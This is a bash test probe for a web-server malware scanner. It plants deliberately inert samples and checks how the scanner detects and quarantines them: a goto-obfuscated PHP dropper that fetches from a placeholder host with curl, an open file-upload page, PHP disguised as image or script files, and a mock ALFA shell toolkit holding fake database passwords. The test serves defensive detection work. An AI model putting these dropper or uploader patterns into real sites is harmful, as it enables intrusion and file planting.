#!/usr/bin/env bash
# SERV-72..77: the same planted files through every way this product looks at a
# file -- a scan with clamd, a scan with clamscan alone, a scan with no ClamAV,
# and the live monitor. A unit test asks a rule; this asks the product.
#
#   bash tests/probes/probe_detection_gaps.sh clamd|clamscan|none|monitor
#
# Run it inside the docker test image, with the product installed. Everything
# planted is inert. Last line: PROBE-COMPLETE checks=N failed=N.
set -uo pipefail
MODE=${1:?usage: probe_detection_gaps.sh clamd|clamscan|none|monitor}
DEST=/usr/local/serverscrub; DB=$DEST/database/serverscrub.db
CLI="php $DEST/backend/cli/serverscrub.php"
A=/home/acct4; W=$A/public_html/gaps; OFF=/tmp/gaps-off
N=0; BAD=0
q()  { sqlite3 -cmd '.timeout 20000' "$DB" "$1"; }
ck() { N=$((N + 1)); if [ "$2" = "$3" ]; then echo "  ok   $1"; else BAD=$((BAD + 1)); echo "  FAIL $1: got '$2', want '$3'"; fi; }
back() { local f; for f in $OFF/*; do [ -e "$f" ] && mv "$f" "$(basename "$f" | tr + /)"; done; }
trap back EXIT
[ -d "$A" ] || { echo "no $A: seed the accounts first"; exit 3; }

q "INSERT OR REPLACE INTO settings(key,value) VALUES('license_protection_ok','1'),('license_flag_at',strftime('%s','now')),('license_status','Active'),('auto_quarantine','1'),('policy_high_action','delete'),('auto_prevent','1')"
q "DELETE FROM threats"; q "DELETE FROM security_events WHERE type='attack_toolkit'"
rm -rf "$W"

plant() {
python3 - "$1" <<'PY'
import os, sys
W = sys.argv[1]
def w(p, c):
    p = W + '/' + p; os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, 'w').write(c)
g = '<?php goto Xa1b2; Xa1b2: $u = "http://x.invalid/a"; goto Qz9; Qz9: $c = curl_init($u); file_put' + '_contents("/nonexistent/x", curl_exec($c));'
w('x.php', g); w('index.php0', g)
up = '<?php if (isset($_FILES["f"])) { move_upl' + 'oaded_file($_FILES["f"]["tmp_name"], $_FILES["f"]["name"]); } ?>\n<form method="post" enctype="multipart/form-data"><input type="file" name="f"></form>'
w('up.php', up); w('wp-content/plugins/zz/languages/up.php', up)
w('logo.gif', '<?php if (false) { $x = base64' + '_decode($_PO' + 'ST["x"]); }')
w('real.gif', 'GIF89a' + '\0' * 900); w('word.png', '<?php echo "hi";')
w('wp-includes/js/a.min.js', '<?php @include "b.txt";')
w('index.php', '<?php echo "the customer";')
w('ALFA_DATA/alfacgiapi/p.alfa', '#!/usr/bin/perl\n# inert\n')
w('ALFA_DATA/index.php', '<?php // inert\n')
for i in (1, 2, 3): w('ALFA_DATA/alfasymlink/zz%d~site.txt' % i, "<?php\ndefine('DB_PASSWORD', 'zz-FAKE-%d');\n" % i)
os.symlink('/', W + '/ALFA_DATA/root')
w('wp-content/upgrade-temp-backup/plugins/zz-paid/blob.php', "<?php\n$d = '" + 'QUFB' * 200 + "';\n")
w('wp-content/upgrade-temp-backup/plugins/zz-paid/bad.php', g)
w('big.php', '<?php\n' + '$a=$b;' * 60000)
for i in range(200): w('after/f%d.php' % i, '<?php echo %d;' % i)
PY
}
row() { q "SELECT replace(replace(threat_name,'SG.WP.',''),'.recurring','')||' '||severity||' '||status FROM threats WHERE file_path='$W/$1' ORDER BY id DESC LIMIT 1"; }

if [ "$MODE" = monitor ]; then
    mkdir -p "$W"
    SG_ROOT=$DEST python3 $DEST/backend/daemon/monitor.py > /tmp/gaps-mon.log 2>&1 & M=$!
    trap 'kill $M 2>/dev/null; back' EXIT
    for i in $(seq 1 90); do grep -qE 'Engine:|polling:' /tmp/gaps-mon.log && break; sleep 1; done
    sleep 4; plant "$W"; sleep "${WAIT:-60}"
else
    mkdir -p $OFF
    if [ "$MODE" != clamd ]; then pkill -x clamd; sleep 1; fi
    if [ "$MODE" = none ]; then
        for b in /usr/bin/clamscan /usr/bin/clamdscan /usr/local/cpanel/3rdparty/bin/clamscan; do
            [ -e $b ] && mv $b "$OFF/$(echo $b | tr / +)"; done
    fi
    plant "$W"
    $CLI scan "$W" --full > /tmp/gaps-scan.log 2>&1
    J=$(q 'SELECT MAX(id) FROM scan_jobs')
    for i in $(seq 1 90); do case "$(q "SELECT status FROM scan_jobs WHERE id=$J")" in running|queued|pending) sleep 1 ;; *) break ;; esac; done
    echo "  ..   job: $(q "SELECT status||', '||files_scanned||' files, '||COALESCE(stop_reason,'') FROM scan_jobs WHERE id=$J")"
    # Asked for clamd and given clamscan is not a clamd result.
    case $MODE in clamd) want='scan engine: clamd' ;; clamscan) want='scan engine: clamscan' ;; none) want='' ;; esac
    [ -z "$want" ] || ck "the scan used $MODE" "$(grep -h "Scan job $J: scan engine" $DEST/logs/*.log | grep -c "$want")" 1
    ck 'SERV-72: the files after the crafted one were reached' "$(q "SELECT files_scanned>=200 FROM scan_jobs WHERE id=$J")" 1
fi

ck 'SERV-73: x.php'                    "$(row x.php)"      'goto_flattened_dropper critical quarantined'
ck 'SERV-73: index.php0'               "$(row index.php0)" 'goto_flattened_dropper critical quarantined'
ck 'SERV-74: uploader'                 "$(row up.php)"     'open_upload_page high quarantined'
ck 'SERV-74: uploader in a plugin'     "$(row wp-content/plugins/zz/languages/up.php)" 'open_upload_page high quarantined'
ck 'SERV-75: PHP named .gif'           "$(row logo.gif)"   'php_disguised critical quarantined'
ck 'SERV-75: PHP named .js in core'    "$(row wp-includes/js/a.min.js)" 'php_disguised critical quarantined'
ck 'SERV-75: harmless PHP named .png'  "$(row word.png)"   'php_disguised_review medium active'
ck 'SERV-75: a real GIF'               "$(row real.gif)"   ''
ck 'SERV-76: the folder'               "$(row ALFA_DATA)"  'attack_toolkit_dir high active'
ck 'SERV-76: its script'               "$(row ALFA_DATA/alfacgiapi/p.alfa)" 'attack_toolkit_file critical quarantined'
ck 'SERV-76: its index page'           "$(row ALFA_DATA/index.php)" 'attack_toolkit_file critical quarantined'
ck 'SERV-76: three copied settings'    "$(q "SELECT COUNT(*) FROM threats WHERE threat_name='SG.WP.copied_site_config' AND status='quarantined' AND file_path LIKE '$W/%'")" 3
ck 'SERV-76: one alert'                "$(q "SELECT COUNT(*) FROM security_events WHERE type='attack_toolkit' AND target='$W/ALFA_DATA' AND description LIKE '%3 copied%'")" 1
ck 'SERV-76: the link is still there'  "$([ -L "$W/ALFA_DATA/root" ] && echo yes)" yes
ck 'SERV-76: no password in the logs'  "$(grep -rl 'zz-FAKE' $DEST/logs 2>/dev/null | wc -l)" 0
ck 'the customer index.php'            "$(row index.php)$([ -f "$W/index.php" ] && echo there)" there
ck 'SERV-77: update copy left'         "$([ -f "$W/wp-content/upgrade-temp-backup/plugins/zz-paid/blob.php" ] && echo there)" there
ck 'SERV-77: backdoor in it is not'    "$(row wp-content/upgrade-temp-backup/plugins/zz-paid/bad.php)" 'goto_flattened_dropper critical quarantined'
echo "PROBE-COMPLETE mode=$MODE checks=$N failed=$BAD"
[ "$BAD" = 0 ]
